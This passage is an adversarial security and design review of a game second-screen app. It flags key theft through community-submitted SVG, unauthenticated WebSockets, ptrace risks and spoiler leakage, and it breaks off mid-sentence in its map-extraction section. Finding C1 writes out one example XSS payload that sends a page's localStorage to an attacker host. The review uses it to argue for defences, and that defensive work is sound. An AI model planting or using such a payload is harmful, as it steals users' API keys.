# Adversarial Design Review — GameSlate

> **Status:** Red-team review of the design docs as written (`README.md`, `docs/architecture.md`,
> `docs/extraction-and-maps.md`, `docs/verification-and-runbooks.md`), checked against the actual
> reference host (`chimeraos`, ChimeraOS 49-1, Wi-Fi only, DHCP, Gamescope session).
> **Stance:** Deliberately hostile. Every claim is treated as false until the design proves it.
> **Review date:** 2026-11-26.

Items marked **(verify)** are risks that are plausible from first principles but haven't been
reproduced on the reference box yet. They need a spike before anyone writes code that depends on
the opposite assumption.

---

## Executive Summary

The core idea (a dumb daemon, a smart phone, a community registry) is sound. Several of the
design's headline guarantees are wrong, though, and they are wrong in ways that break user trust:

1. **"Zero secrets on the PC" is security theater.** The PC serves the JavaScript that handles the
   API key, over plaintext HTTP, and that page also renders community-submitted SVG and Markdown
   which "go live immediately". One malicious registry PR can steal every user's LLM key.
2. **The browser origin is a DHCP lease.** `http://<pc-host>:4310` is the storage key for the
   API key, the chat history and the cached state. When the lease changes, all of it silently
   disappears. The reference box has no DHCP reservation.
3. **"Phone keeps working when the PC is off" is false.** There is no Service Worker on an
   insecure origin, so a cold launch with the PC off loads nothing. The same insecure context also
   rules out the Screen Wake Lock API, which a second-screen app needs more than anything else.
4. **Save files are not live state.** Ship of Harkinian writes `.sav` only when the player saves.
   The "100% reliable inventory" can be hours stale, and the "Do I have the items yet?" chip will
   then give confidently wrong answers.
5. **Symbol tables locate globals. They don't give you struct layouts.** `g_Vars` resolving by
   name says nothing about field offsets on a rolling `ci-dev-build`, or across the PAL, NTSC and
   JPN binaries, which are compiled with different `VERSION` ifdefs.
6. **`ptrace_scope=0` system-wide** on a Steam box is a large, persistent security regression that
   the design files under "recommended". On Windows, the same reader model is how you get
   anti-cheat bans and AV quarantines.
7. **Spoiler safety is done by instruction, not by construction.** The design hands the LLM the
   answer in a 2–6 KB guide and asks it not to say it. That can't work in a non-linear game, and it
   can't work at all under the SoH Randomizer or Master Quest.
8. **The verification harness would inject a virtual gamepad into the household's live Steam
   session.** It also assumes `x11grab` can see Gamescope-composited frames, and that
   `SDL_VIDEODRIVER=dummy` can run an OpenGL 3 game. Neither is safe to assume.
9. **The "derived geometry is clean licensing" claim doesn't hold.** An MIT repo can't relicense
   Nintendo's or Rare's level geometry.

There are 9 critical findings, 13 high, 12 medium and 8 low/nit. A consolidated re-architecture is
at the end.

---

## Severity Legend

| Severity | Meaning |
|---|---|
| **CRITICAL** | Security compromise, account/ban risk, silent data loss, or a headline feature that cannot work as specified. Must be redesigned before v0.1. |
| **HIGH** | Feature works in demos but fails routinely for real users or on the reference box. Must be addressed before public release. |
| **MEDIUM** | Significant UX, maintenance or correctness debt; fix before the community scales. |
| **LOW / NIT** | Doc errors, optimistic numbers, polish. |

---

## CRITICAL

### C1. Community registry content gets script access to the page that holds the API keys

**Claim under review:** *"Community PRs improving maps or walkthrough hints go live to users
immediately"* plus *"Keys are stored strictly in the user's mobile browser `localStorage`."*

**Reality:** The only thing that isolates keys in `localStorage` is the origin. Any script that
runs on `http://<pc-ip>:4310` can read `localStorage.getItem('anthropicKey')`. The design pulls
these into that origin at runtime:

- **SVG floorplans** from GitHub. To style them, highlight rooms and overlay a pin, they will
  almost certainly be inlined into the DOM (`innerHTML`, `dangerouslySetInnerHTML`, or a fetched
  `<svg>` injected into the tree). An inline SVG can carry `<script>`, `onload=`,
  `<foreignObject>` with HTML, `<a href="javascript:">`, and so on.
- **Markdown guides.** Most Markdown renderers pass raw HTML through by default.
- **`chat_chips` and labels in `manifest.json`.** These are fine as text and dangerous if any
  component ever renders them as HTML.

**Failure scenario:** A contributor submits a PR titled "fix Water Temple 2F alignment". The diff
is 400 lines of regenerated SVG path data, and line 311 contains
`<image href="x" onerror="fetch('https://evil/'+btoa(JSON.stringify(localStorage)))"/>`. A
maintainer skims the diff and merges. jsDelivr serves the file to every user, and every Claude,
Gemini and OpenRouter key is exfiltrated within hours. These are uncapped org keys by default, so
users end up with real bills.

**Fixes:**

1. **Never inline registry SVG as markup.** Pick one:
   - Render it as `<img src>` or a CSS `background-image`. Scripts don't execute in image
     context. Put the pin and overlays in a separate, app-owned `<svg>` layer on top.
   - Or parse it with a strict allowlist sanitizer (DOMPurify `USE_PROFILES: {svg: true}`, with
     `foreignObject`, `use` pointing at external hrefs, `image` and all `on*` stripped), and also
     have CI reject any SVG containing elements outside a minimal set (`svg, g, path, polygon,
     polyline, rect, circle, line, text, title`).
2. **Restrict the registry SVG format** to what `tools/extract-map` emits, and lint it in CI with
   an XML schema rather than leaving it to review.
3. **Markdown:** render with HTML disabled (`markdown-it` with `html: false`), or better, don't
   render guides as Markdown at all (see C7).
4. **Strict CSP served by the daemon:** `default-src 'self'; script-src 'self'; connect-src 'self'
   ws://<host>:4310 https://api.anthropic.com https://generativelanguage.googleapis.com
   https://openrouter.ai https://cdn.jsdelivr.net; img-src 'self' https://cdn.jsdelivr.net data:;
   object-src 'none'; base-uri 'none'`. Because `connect-src` is closed, an injected payload
   can't exfiltrate to arbitrary hosts.
5. **Don't let registry changes go "live immediately".** Pin the registry by release tag or commit
   SHA (see H11), and ship an `index.json` that lists a SHA-256 per file, which the client checks
   before use.
6. **Key hygiene in the UI:** tell users to create a dedicated, spend-capped key (an Anthropic
   workspace with a monthly limit, a Google AI Studio key with quota caps, an OpenRouter key with
   a credit limit). Show this in the key-entry dialog, not in a README.

---

### C2. The browser origin is a DHCP lease, so IP drift silently wipes keys, history and state

**Claim under review:** *"Even after the gaming PC powers off, the phone retains the last known
game state and hint thread."*

**Reality:** Web storage is partitioned by origin, meaning scheme, host and port. The origin here
is `http://<pc-host>:4310`. The reference box is on **DHCP with no reservation**
(`README.md`, Open items). Its Wi-Fi drops out regularly, and every reconnect is a chance for the
router to hand out a different lease.

**Failure scenario:** The router reboots after a firmware update and the PC comes back as
`192.168.1.52`. The user scans the new QR code. The app opens with no API key and no chat
history, and says "Welcome! Enter your key". Their data still exists, orphaned under the old
origin. There is no in-browser way to migrate it, and the user assumes the app lost it. The
home-screen icon still points at `.37` and now shows a browser error page.

**Fixes:**

1. **Make a DHCP reservation a hard prerequisite** in the onboarding runbook, and have the daemon
   warn loudly when it detects that its address is DHCP-assigned and has changed since the last
   run. Do the reservation for `chimeraos` now; it's already an open item.
2. **Use a stable hostname instead of the IP.** Have the daemon advertise
   `gameslate-<hostname>.local` over mDNS (a pure-JS responder such as `multicast-dns`, so there's
   no dependency on Avahi being in the immutable image). The QR code should encode the hostname.
   iOS resolves `.local` natively. Android resolution is inconsistent across versions and vendors
   **(verify on target phones)**, so treat mDNS as an improvement on top of the reservation, never
   a replacement for it.
3. **Add explicit export and import** of settings and history (a JSON file download or a
   copy-paste blob) so that an origin change is recoverable.
4. **Fix the port permanently.** `:4310` must never auto-increment on `EADDRINUSE`. Fail loudly
   instead, because a new port is a new origin.

---

### C3. Insecure context: no Service Worker, no Wake Lock, no WebCrypto, so the "offline slate" promise fails

**Claim under review:** *"Standard HTTP `Cache-Control` + `IndexedDB` state caching covers 99% of
needs."*

**Reality:** `http://192.168.x.x` is not a secure context. The design acknowledges that Service
Workers are missing but underestimates what that costs, and doesn't list the other losses:

| API | Needed for | Available on `http://<lan-ip>`? |
|---|---|---|
| Service Worker | Loading the app shell when the PC is off; offline "last known state" | **No** |
| Screen Wake Lock (`navigator.wakeLock`) | Keeping the phone screen on during play, which is the core second-screen use case | **No** |
| `crypto.subtle` | Any at-rest encryption of the API key, or hashing for registry integrity (C1) | **No** |
| `crypto.randomUUID` | Session and message IDs | **No** |
| Async Clipboard (`navigator.clipboard`) | Copying hint text or exporting settings (C2) | **No / restricted** |
| Web App Manifest install (Android) | A real installable PWA with its own window | **Degraded:** it becomes a shortcut, not an install |

**Failure scenarios:**

- The PC is off. The user taps the GameSlate home-screen icon to reread last night's hint. There's
  no Service Worker and no HTTP cache entry the browser is willing to use for a navigation to an
  unreachable host, so they get "This site can't be reached". The *"phone retains last known
  state"* promise only holds while the tab happens to still be alive in memory.
- The user puts the phone face-up on the coffee table. Thirty seconds later the screen dims and
  locks, JavaScript suspends, the WebSocket dies, and the "live slate" is dark every time they
  glance at it.
- **iOS-specific:** a home-screen web clip runs in its own storage partition, separate from Safari
  tabs on the same origin. A user who entered their key in Safari and then "Added to Home Screen"
  sees an empty app. Separately, Safari's ITP deletes script-writable storage for sites the user
  hasn't interacted with in 7 days of Safari use. A user who games once a fortnight loses their key
  on a regular schedule. Web clips are exempt from this but suffer from the partition problem
  above.
- **Chrome HTTPS-by-default:** Chrome has announced that "Always Use Secure Connections" will be on
  by default, with interstitial warnings for HTTP navigations. **(verify the current behaviour for
  private-IP origins on the Chrome version the target phones run)**. If the warning applies, every
  cold launch shows a scary interstitial.

**Fixes:**

1. **Wake lock:** use the muted, looping, inline `<video>` fallback (the NoSleep.js technique),
   which works without a secure context. Gate it behind a "Keep screen on" toggle and say plainly
   that it costs battery.
2. **Offline:** stop promising a cold-start offline mode on the HTTP tier. Promise "your last state
   survives in this tab, and in storage for the next time the PC is on". Be honest in the docs.
3. **Offer an optional secure tier** for users who want the full PWA:
   - **Tailscale:** `tailscale serve` gives the daemon a real Let's Encrypt cert on
     `<machine>.<tailnet>.ts.net`. That makes it a secure context and a stable origin (which also
     fixes C2), and `wss://` works with no mixed-content problem. This is the lowest-friction
     "real HTTPS on LAN" available to home users.
   - **Bring your own domain:** DNS-01 ACME cert for `slate.example.com` pointing at the LAN IP.
     Power users only.
   - Reject self-signed certs. They need certificate installation on the phone, and iOS needs a
     profile plus a separate trust toggle. That's a support nightmare.
4. **Don't build on `crypto.subtle` or `randomUUID`** in the HTTP tier. Polyfill IDs from
   `crypto.getRandomValues`, which *is* available in insecure contexts.
5. **Say plainly** that "encrypting the key in localStorage" is pointless in this threat model
   (the same origin's JavaScript holds the decryption key) and don't ship fake protection.

---

### C4. "Zero secrets on the PC" misstates the trust boundary: the PC serves the key-handling code over plaintext HTTP

**Claim under review:** *"Dumb, Auditable PC Daemon (Zero Internet, Zero Secrets)."*

**Reality:** The key never rests on the PC, but **the PC controls every byte of JavaScript that
handles the key.** It serves that JavaScript over unauthenticated, unencrypted HTTP on a Wi-Fi
LAN. The real trust boundary is "anything that can modify `~/.local/share/gameslate/`, or sit on
the LAN path, owns your key". That set includes:

- any process running as `gamer`, which with `ptrace_scope=0` (C5) means any compromised game,
  mod, or Proton prefix;
- any LAN device that can ARP-spoof the PC (an IoT device, a guest's laptop);
- a compromised daemon update.

The daemon also exposes a WebSocket with **no authentication and no Origin check.** Browsers don't
apply CORS to WebSockets, so any web page open on any LAN device can connect to
`ws://<pc-host>:4310/ws` and stream what you're playing and where you are. The data is
low-sensitivity, but the design doesn't acknowledge the exposure at all. The `/dev-registry/`
route is a second exposure: if it serves files from a configurable path, that's a path-traversal
surface.

**Fixes:**

1. **Rewrite the principle honestly:** "The PC never stores or sees your key, but it serves the
   code that uses it. Treat the PC and your LAN as trusted, or use the HTTPS tier."
2. **WebSocket hardening:** reject upgrades whose `Origin` doesn't match the daemon's own
   origin(s). Require a pairing token: put a random 128-bit token in the QR URL fragment
   (`#t=…`); the client stores it and sends it as the first WS message. Rotate it with
   `gameslate pair --reset`.
3. **Serve `/dev-registry/` only when the daemon runs with `--dev`.** Bind it to a fixed directory,
   use `realpath` containment checks, and serve it read-only.
4. **Use SRI and hashed filenames** for the app bundle, and publish the release hashes. That makes
   "auditable" mean something: a user can compare the served `index.html` hash with the GitHub
   release.

---

### C5. `ptrace_scope=0` as the "recommended" setup is a persistent system-wide security regression, and a ban risk next to anti-cheat

**Claim under review:** *"Recommended on dedicated gaming boxes: Persist
`kernel.yama.ptrace_scope = 0`."*

**Reality:**

- `ptrace_scope=0` lets **every process running as `gamer`** attach to and **read and write**
  (`/proc/<pid>/mem` is writable under the same `PTRACE_MODE_ATTACH` check) every other `gamer`
  process. On this box those processes include the **Steam client and `steamwebhelper`, which hold
  session tokens**; every Proton prefix (third-party Windows code); every AppImage emulator; and
  any mod DLL. A "dedicated gaming box" is not low-value. It is a logged-in Steam account with a
  payment method, running a large amount of unsandboxed third-party code.
- The daemon is "read-only" only by convention. Nothing in the kernel enforces it.
- **Anti-cheat:** the box runs Proton titles. On Linux, user-mode anti-cheat under Proton (EAC and
  BattlEye Proton runtimes) is an opaque, changing target, and whether it notices foreign readers
  of `/proc/<pid>/mem` is undocumented **(verify per title; assume hostile)**. On **Windows**,
  `OpenProcess(PROCESS_VM_READ)` against a protected process is exactly the behaviour that kernel
  anti-cheats (EAC, BattlEye, Vanguard, Ricochet) log, strip handles for, and sometimes ban on.
  **VAC bans are permanent and account-wide.** "It's just reading" is not a defence those systems
  accept.
- `setcap cap_sys_ptrace=eip` is the *broader* grant. It bypasses Yama **and** uid checks, so the
  holder can read any process, including root-owned ones. If you put it on a Node SEA binary, you
  have to prove that no input path (`NODE_OPTIONS`, `--require`, inspector flags, a loaded plugin)
  can make that binary run arbitrary JS **(verify the SEA's handling of `NODE_OPTIONS` under
  `AT_SECURE`)**. Capabilities also disappear on every binary update, and re-applying them needs
  `sudo` on a box where **PAM faillock locks the account after 3 wrong attempts** (`notes.md`).
  Auto-update plus setcap becomes a loop of support tickets.
- Run `findmnt /home` and check for `nosuid`. If `/home` (where the binary would live under
  `~/.local/share/gameslate`) is mounted `nosuid`, file capabilities are silently ignored
  **(verify on ChimeraOS)**.

**Fixes (in priority order):**

1. **Launcher-as-ancestor (no sysctl, no caps).** Under `ptrace_scope=1`, Yama allows an *ancestor*
   to read its descendants. Ship `gameslate-run`, set as the Steam launch option or the Chimera
   YAML `cmd` (`gameslate-run %command%`). It spawns the game as its child and either reads memory
   itself and streams decoded state to the daemon over a Unix socket, or is the daemon's attach
   point. Ancestry holds through `reaper` and `steam-launch-wrapper` because the game is still a
   descendant **(verify that the Steam Linux Runtime / pressure-vessel doesn't put the game in a
   separate PID namespace for the titles you care about)**.
   - ⚠️ Changing the Chimera YAML `cmd` **mints a new shortcut appid** and orphans playtime and
     artwork (`perfect-dark-setup.md`). Use `params`/`LaunchOptions` or a wrapper that keeps the
     `cmd` string identical, and document this trap in the runbook.
2. **Cooperative telemetry for decomp ports (the best long-term option; see H2).** Upstream an
   opt-in state export socket to the ports themselves. It needs no ptrace at all.
3. **A hard allowlist in the daemon.** The memory reader may only open a PID whose
   `/proc/<pid>/exe` **build-id** matches a plugin's declared target. No heuristic scanning and no
   "attach to whatever has `SteamAppId=X`".
4. **Anti-cheat denylist and a Windows policy:** ship a registry list of anti-cheat-protected
   AppIDs and executables, and never open handles to them. On Windows, use
   `PROCESS_QUERY_LIMITED_INFORMATION` only for detection. Allow `PROCESS_VM_READ` only for
   allowlisted, offline-only, non-anti-cheat titles, and show a one-time warning naming the ban
   risk.
5. If `ptrace_scope=0` stays in the docs at all, move it to "Unsupported / at your own risk" with
   the threat list above. Don't call it "recommended".

---

### C6. Ship of Harkinian save files are stale snapshots, not live state

**Claim under review:** *"Watching `saves/*.sav` provides rich, 100% reliable inventory/quest state
immediately."*

**Reality:** OoT, and SoH by default, write the save file **only on an explicit save, a game-over
save, or specific scripted events.** SoH has an *optional* autosave enhancement that is off by
default **(verify the current default)**. The `.sav` is the state as of the last save, which can be
hours behind.

**Failure scenarios:**

- The user gets the Hookshot in the Shadow Temple and taps 🎒 *"Do I have the items needed here
  yet?"*. The save says no Hookshot, and the LLM confidently says "You'll need the Hookshot, which
  you don't have yet".
- `fs.watch` fires while SoH is still writing the JSON. Unless SoH writes atomically (temp file
  then rename) **(verify)**, the reader gets truncated JSON, `JSON.parse` throws, and the plugin
  either crashes or blanks the inventory.
- **Path assumption:** the doc says `saves/file*.sav`. SoH has historically used a `Save/`
  directory **(verify on the installed version)**. A case-sensitive filesystem plus the wrong
  directory means the watcher never fires.
- `fs.watch` on a file that is replaced by rename loses the watch on Linux, because inotify tracks
  the inode. Watch the directory, not the file.

**Fixes:**

1. **Make RAM the source of truth for live inventory.** `gSaveContext` is a global, so it's the
   same symbol-resolution problem as `gPlayState`, which you have to solve anyway. Use the `.sav`
   only for bootstrap, for cold-start "last known" state, and as a cross-check.
2. Label save-derived fields in `GameState` with provenance and freshness:
   `{ source: "save", asOf: <mtime> }` versus `{ source: "ram", frame: N }`. The UI and the prompt
   must show "as of last save, 2 h ago" when RAM isn't available.
3. Watch the directory, debounce by about 250 ms, parse with a retry, and keep the last good state
   on parse failure.

---

### C7. Spoiler safety by prompt instruction can't work, especially in non-linear OoT, Randomizer and Master Quest

**Claim under review:** *"Area Guide Markdown (2–6 KB targeted slice) + Strict Spoiler Rules: Never
mention plot twists, bosses, or items beyond objectives/flags not yet reached."*

**Reality:**

- **The guide is the spoiler.** A 2–6 KB area guide for Kakariko Village describes the Shadow
  Temple entrance, the Lens of Truth, Bongo Bongo and the Sheik reveal, because that's what
  Kakariko content *is*. Handing the model the answer and telling it not to say it is a guardrail
  that fails open. Models leak through phrasing ("you'll want to come back once you can see
  invisible things…"), through follow-up questions, and through the Tier-3 escalation chip, which
  is literally "just give me the answer".
- **`locationId` is not a progress coordinate in a non-linear game.** The same location has
  different spoiler boundaries as child or adult Link, before or after the Forest Temple, with or
  without the Ocarina of Time. "Current location" plus "raw flags" doesn't define what the player
  is allowed to know.
- **Raw flags mean nothing to an LLM.** `eventChkInf[3] & 0x0010` is noise. If you decode it to
  `"met_sheik_at_temple_of_time": true`, the flag *name* is itself a spoiler for a player who
  hasn't reached that point.
- **The model already knows OoT in full.** With weak grounding it will fill gaps from training
  data, which includes every spoiler, the 3DS remake's differences, and Master Quest layouts mixed
  with vanilla ones. That's hallucination with a confident tone.
- **SoH Randomizer and Master Quest:** SoH ships a full randomizer (item, entrance and dungeon
  shuffle) and supports MQ dungeons, optionally mixed per dungeon. Under either, **every static
  guide is wrong, and every chip answer is wrong in a way that wastes the player's time.**

**Failure scenario:** A first-time player in Kokiri Forest taps 🧭 *"Where should I go from this
room?"* at Tier 1. The Kokiri guide mentions that the forest is "later overrun with monsters
after…". The model paraphrases the time-skip into its nudge, and the game's biggest reveal is
spoiled by a "subtle nudge".

**Fixes (spoiler-safe by construction):**

1. **Replace free-form area guides with a gated hint graph.** Each hint is an atomic node:
   ```yaml
   - id: kak-well-lens
     requires: { flags: [drained_well], age: child }   # must all be true
     excludes: { items: [lens_of_truth] }              # irrelevant once owned
     reveals: [lens_of_truth, bottom_of_the_well]      # spoiler tags this node discloses
     tiers:
       1: "Something in the village changed after you played a certain song at the windmill."
       2: "The well in the village centre is accessible now."
       3: "Drop into the drained well and find the Lens of Truth."
   ```
2. **The client filters before the prompt.** Only nodes whose `requires` are satisfied, and whose
   `reveals` tags are already known or are being explicitly requested at that tier, are sent to
   the model. The LLM never sees content the player isn't allowed to have. Its job shrinks to
   choosing and rephrasing, plus "I don't have a hint for that" when nothing matches.
3. **Pre-author all three tiers** so that Tier 1 isn't a lossy LLM compression of Tier 3.
4. **Detect Randomizer and MQ** from the save or RAM (randomizer seed and settings, per-dungeon MQ
   flags). In rando, disable static hints entirely and switch to state-only tooling (a checklist of
   locations checked, items found, in-game hint stones read). Key MQ dungeons to separate hint
   graphs **and separate maps** (MQ dungeon layouts differ).
5. **Ground the model explicitly:** "Use only the provided HINTS. If none applies, say you don't
   know. Don't use outside knowledge of this game." Add a client-side post-filter that blocks
   replies mentioning any spoiler-tag lexicon term (boss names, key item names) not in the
   permitted set, and regenerates or redacts.
6. **Ban Tier 3 for anything tagged `plot`.** Mechanical answers can be explicit; story beats can
   never be.

---

### C8. The verification harness injects into the household's live session

**Claim under review:** Layer 3 *"Autonomous Live Closed-Loop Harness over SSH"* against the
primary Gamescope session.

**Reality:** `/dev/uinput` devices are **global**. A virtual Xbox pad created by the harness shows
up in the live Gamescope session no matter which "isolated" display the test game runs on.

**Failure scenarios:**

- Someone is on the sofa playing PD with the Stadia pad. An agent kicks off `verify-loop` over SSH.
  Steam Input enumerates the new virtual pad, the player-1 slot is reassigned, and Joanna walks
  forward for 1.5 s, turns 90°, and opens the pause menu in the *real* game. Alternatively the
  real pad loses slot 1 entirely. The README already records that the PD port uses one controller,
  and the slot is decided by SDL enumeration order.
- The harness launches `pd.pal.x86_64` onto `:0`/`:1` while someone watches Netflix through the
  Shield. Gamescope's focus logic raises the new window and hijacks the TV, and possibly triggers
  the Hue Sync / Game Mode automations wired to the PC (`entertainment-setup.md`).
- The harness "attaches to a running session" and its cleanup step kills what it believes is its
  test instance, which is actually the user's game with two hours of unsaved progress.

**Fixes:**

1. **Hard interlock:** the harness refuses to run if any controller other than its own is connected
   (`bluetoothctl devices Connected` is non-empty, or `/dev/input/js*` exists before it starts), or
   if a non-harness game process is running, unless `--i-know-the-house-is-empty` is passed.
2. **Prefer per-display keyboard injection over a global uinput pad** for isolated runs. Use
   `xdotool --display :N` (or XTEST) into a *nested* Gamescope's own Xwayland. That scope is local
   to that X server. The PD port has keyboard and mouse bindings; use them.
3. If uinput is unavoidable, give the device a **unique VID/PID** and launch the game under test
   with `SDL_GAMECONTROLLER_IGNORE_DEVICES_EXCEPT=0xVVVV/0xPPPP` (or the
   `SDL_HINT_GAMECONTROLLER_IGNORE_DEVICES*` hints). Destroy the device in a `trap` on every exit
   path. Steam Input will still see it, so the interlock in step 1 is still required.
4. **Track only processes the harness spawned:** use its own process group and kill only that
   PGID, never by name.
5. **Detect a busy TV:** check the HA `media_player` and Sync Box state (it's already integrated)
   before touching the primary display.

---

### C9. "Clean licensing" for derived geometry is false; the repo would redistribute Nintendo and Rare level data

**Claim under review:** *"Clean licensing: Only clean geometric vector outlines are committed to
GitHub — zero copyrighted textures or ROM dumps."*

**Reality:** Level layouts are part of a copyrighted work. A floorplan computed from the original
collision mesh is a **derivative of the ROM's data**, not a clean-room work. Being "only vectors"
doesn't change who owns the geometry, any more than tracing a photo makes the trace yours. MIT
can't license what the project doesn't own. Fan maps are widespread and are rarely enforced
against, but a repo whose explicit pipeline is "extract ROM geometry, commit the output" is an easy
DMCA target. Nintendo is the most active enforcer in the industry, and a takedown would take the
whole registry offline, maps and guides together. Guides carry the same risk: contributors will
paraphrase or copy published walkthroughs and wiki text, some of which is CC BY-SA and so
incompatible with being merged into an MIT tree.

**Fixes:**

1. **Generate maps locally, on the user's machine, from the user's own data.** The reference box
   already holds `pd.pal-final.z64` and `oot.o2r`. Ship `tools/extract-map` as part of the daemon
   (pure JS, no compiler; that fits the box). On first attach, the daemon extracts floorplans from
   the user's ROM or `.o2r` and caches them in `~/.local/share/gameslate/maps/`. This also:
   - eliminates region and version skew between maps and the ROM (PAL vs NTSC, debug vs retail,
     MQ vs vanilla; see H6), and
   - takes the heaviest assets out of the CDN.
2. **The registry ships only hand-authored, original data:** per-floor transform parameters,
   landmark annotations, room names, hint graphs. These are facts and original prose, which are
   much more defensible.
3. **License the registry separately** (for example CC BY 4.0 for original text, with a
   contributor DCO stating "original work, not copied from guides or wikis"). Keep code MIT. Add a
   `registry/LICENSE` and a PR template checkbox.
4. Keep the existing PD artwork pipeline (it pulls wiki cover art onto the local box) **out** of
   the repo for the same reason.

---

## HIGH

### H1. Symbols give you the base address, not the layout; struct drift across the rolling build and the region binaries

**Claim under review:** *"Zero Maintenance on Unstripped Ports… Even if a user recompiles the port
slightly differently, symbol names resolve dynamically."*

**Reality:**

- `.symtab` tells you **where `g_Vars` starts**. It doesn't tell you that `g_Vars.currentplayer` is
  at `+0x284` in this build. The port is distributed as a **rolling `ci-dev-build`** (refreshed
  2026-05-29; the running binary reports `port 514bf7a`). Any upstream commit that adds a field to
  `struct g_vars` or `struct player` (the port keeps adding mouselook, FOV and multiplayer state)
  silently shifts every downstream offset.
- **The PAL, NTSC and JPN binaries are different builds.** The decomp's struct definitions and
  stage tables use `#if VERSION >= VERSION_PAL_…` conditionals, so `pd.pal.x86_64` and
  `pd.x86_64` can have different layouts for the same symbol name. The reference box runs PAL.
- No DWARF is shipped, so offsets can't be derived at runtime.

**Failure scenario:** The user updates the port. Every symbol still resolves, so the plugin reports
"attached ✅", but `position` now reads `player->bondprevpos` and the pin teleports with each
step. Nothing errors. The design has no failure signal for "well-formed but wrong" data.

**Fixes:**

1. **Key offset tables by ELF build-id** (`.note.gnu.build-id`), or by binary SHA-256 if the port
   doesn't emit a build-id, plus the region. Refuse to decode an unknown build. Report
   `capability: "unsupported_build"` and fall back to a save/ROM-only mode instead of producing
   garbage.
2. **Generate offset tables in CI from upstream source:** compile a tiny `offsetof()` probe against
   each tagged upstream commit, for each `ROMID`, in a container (not on the box, which has no
   compiler). Publish the tables keyed by build-id.
3. **Plausibility checks on every decode:** positions finite and inside the stage bounding box,
   heading in range, objective enum values valid, inventory IDs from the known set. Too many
   failures in a row means the plugin auto-detaches and reports "layout mismatch".
4. **Long-term:** see H2. Ask upstream for a stable export, so offsets stop being the project's
   problem.

---

### H2. The design ignores the cheapest robust path: cooperation from the decomp ports

**Reality:** Both day-1 games are **open-source decompilation ports with active upstreams.** All of
the fragility (ptrace, offsets, PIE bases, torn reads, AppImage layout) exists because the design
treats them as hostile closed binaries.

**Fix:** Write a small, opt-in, read-only telemetry export and upstream it to the PD port and to
SoH. For example, `--state-socket=/run/user/1000/pd-state.sock`, or an env var, that emits a
versioned JSON or msgpack frame each N frames: stage, room, position, yaw, health, objectives,
inventory. It's compiled against the real headers, so layout drift goes away; it's emitted on the
game thread between frames, so torn reads go away (H4); and it needs no ptrace (C5). SoH has
already shipped network-facing integrations (Crowd Control, remote/networking features), so
investigate whether an existing channel can carry state before writing a new one **(verify what
the installed SoH build exposes)**. Keep RAM reading as the fallback for closed-source titles only.

---

### H3. Pointer chains through freed and reused memory during loads, menus and stage transitions

**Reality:** PD allocates stage data from its own memory pools, and those pools are reset and
reused on every stage load. During title screens, the Carrington Institute menu, cutscenes, death
and loading, `g_Vars.currentplayer` (and its `prop`) may be null, stale, or pointing into a pool
that's being repopulated. OoT has the same issue: `gPlayState` is torn down and rebuilt on scene
change, and the player actor is re-spawned.

**Failure scenario:** On the Chicago→G5 transition, the reader follows a stale `prop` pointer into
freshly loaded G5 data. It reads `x = 3.2e-41, y = 1.7e+38` and broadcasts that at 5 Hz. The phone
auto-switches floors based on `y`, decides the player is on a floor that doesn't exist, and the map
flickers between layers. Worse, a stale objectives pointer reports "all objectives complete", and
the hint engine congratulates the user.

**Fixes:**

1. **Model the game phase explicitly:** `phase: "title" | "menu" | "loading" | "cutscene" |
   "in_stage" | "paused"`, derived from robust globals (stage number, menu state, frame counter).
   Only decode player and objective structs in `in_stage`.
2. **Require stability before trusting a new chain:** the same stage ID and a monotonically
   increasing frame counter across N consecutive reads after any transition.
3. **Validate pointers:** check that each pointer falls inside a known mapping from
   `/proc/<pid>/maps` (or inside the game's memory pool range) before dereferencing it. Handle
   `EIO` from `pread` as "not attached yet", not as a crash.
4. Make `position` nullable on the wire, and have the UI show "Loading…" rather than the last
   garbage value.

---

### H4. Torn reads from polling live structs without stopping the process

**Reality:** Reading a moving process isn't atomic. Individual aligned 4-byte floats are fine on
x86-64. The problems are:

- multi-field reads (`x, y, z, yaw` can come from two different frames, which is harmless), and
- **multi-step chains** (read pointer, then the object gets freed, then read the object: H3), and
- **arrays mid-update** (an inventory or objective list being rewritten while it's read, giving a
  spurious "lost item" event followed by a "gained item" event, which triggers false toasts and
  hint invalidation).

**Fixes:**

1. **Seqlock-style double read:** read the frame counter (PD's `g_Vars.lvframenum`, OoT's
   `gameplayFrames` or an equivalent), then the payload, then the frame counter again. Accept the
   sample only if the counter didn't change. Retry at most twice.
2. **Debounce discrete changes** (inventory and objectives): a change must persist for 2
   consecutive samples before it's emitted.
3. Don't `PTRACE_SEIZE`/stop the process to get consistency. That's worse: it costs frame time,
   it's visible to anti-cheat, and a crash mid-stop leaves the game frozen.

---

### H5. Ship of Harkinian process identity and the AppImage layout break detection and ELF parsing

**Claim under review:** `aliases.executables: ["soh.appimage", …]` and *"the daemon parses the
binary's ELF `.symtab` header on disk."*

**Reality:**

- An AppImage is a **runtime stub ELF plus an appended SquashFS.** When it runs, it FUSE-mounts
  itself at `/tmp/.mount_<random>/` and `exec`s `AppRun` and then the real binary inside the mount.
  The process's `comm` is the *inner* binary name (for example `soh.elf`, truncated to 15 chars),
  and `/proc/<pid>/exe` points into the random mount. **`soh.appimage` never appears as a running
  executable.**
- Parsing `~/Games/ShipOfHarkinan/soh.appimage` as an ELF parses the **runtime stub**, so the
  symbols are wrong.
- If FUSE isn't available, AppImages fall back to `--appimage-extract-and-run`, which extracts to a
  different, also random, path.
- Release SoH AppImages may well be **stripped** **(verify with `nm` on the inner binary)**, in
  which case `gPlayState` has no symbol and you're doing AoB scanning on day 1.
- The SoH directory on the reference box is spelled **`ShipOfHarkinan`** (sic). Any runbook that
  hardcodes the correct spelling will fail on the very box it was "verified" on.

**Fixes:**

1. **Identify processes by `/proc/<pid>/exe` → build-id**, never by `comm` or the outer filename.
   Read the ELF through `/proc/<pid>/exe` or `/proc/<pid>/map_files/`, which resolves the binary
   that's actually mapped, wherever it's mounted.
2. Treat the alias table as a *detection hint*. Confirm with build-id.
3. Handle `ET_EXEC` (non-PIE, absolute symbols) and `ET_DYN` (PIE, base from
   `/proc/<pid>/maps`) separately. Check which one each port actually is.

---

### H6. Map extraction is harder than "slice walkable triangles by Y"

**Claim under review:** Pipeline A gives *"1:1 mathematical alignment out of the box (zero manual
guesswork)"* and *"multi-floor auto-switching driven by `state.position.y`."*

**Reality per game:**

- **Perfect Dark:** walkable surfaces are in the stage's **tile (collision) data**, not in the
  `bg` room display lists. Display geometry includes ceilings, decorative overhangs and backfaces,
  and rendering it top-down produces a mess. The stage files are compressed with Rare's custom
  compression, and rooms are linked by **portals**. Levels like dataDyne Central (a tower with many
  floors), Area 51 (ramps, lifts, multi-level hangars) and the Chicago storm drains under the
